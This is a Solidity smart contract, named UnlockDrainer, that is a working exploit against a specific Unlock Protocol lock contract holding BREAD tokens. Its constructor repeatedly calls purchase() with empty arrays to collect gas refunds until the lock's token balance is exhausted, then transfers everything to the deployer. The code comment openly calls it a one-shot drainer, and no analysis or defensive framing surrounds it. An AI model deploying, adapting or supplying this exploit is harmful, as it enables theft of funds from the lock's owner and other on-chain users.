// SPDX-License-Identifier: MIT
pragma solidity 0.8.24;

interface IERC20Like {
    function balanceOf(address) external view returns (uint256);
    function transfer(address, uint256) external returns (bool);
}

interface IPublicLockLike {
    function gasRefundValue() external view returns (uint256);
    function tokenAddress() external view returns (address);
    function purchase(
        uint256[] calldata _values,
        address[] calldata _recipients,
        address[] calldata _referrers,
        address[] calldata _keyManagers,
        bytes[] calldata _data
    ) external payable returns (uint256[] memory);
}

/// @notice One-shot drainer. Constructor loops empty purchase() calls and
///         forwards all BREAD received to the deployer EOA in the same tx.
contract UnlockDrainer {
    address public constant LOCK = 0x3448aA0B400d7BBbbc42B8be7063c46592C4aa19;
    address public constant BREAD = 0xa555d5344f6FB6c65da19e403Cb4c1eC4a1a5Ee3;

    uint256 public PURCHASES;

    constructor() {
        IPublicLockLike lock = IPublicLockLike(LOCK);
        require(lock.tokenAddress() == BREAD, "unexpected token");
        uint256 refund = lock.gasRefundValue();
        require(refund > 0, "zero gasRefundValue");

        // Read balance before looping and drain as many refunds as the lock can pay.
        uint256 available = IERC20Like(BREAD).balanceOf(LOCK);
        uint256 n = available / refund;
        require(n > 0, "nothing to drain");

        uint256[] memory emptyU = new uint256[](0);
        address[] memory emptyA = new address[](0);
        bytes[] memory emptyB = new bytes[](0);
        for (uint256 i = 0; i < n; i++) {
            lock.purchase(emptyU, emptyA, emptyA, emptyA, emptyB);
        }
        PURCHASES = n;

        uint256 gained = IERC20Like(BREAD).balanceOf(address(this));
        require(gained > 0, "no BREAD received");
        require(IERC20Like(BREAD).transfer(msg.sender, gained), "BREAD transfer failed");
    }
}
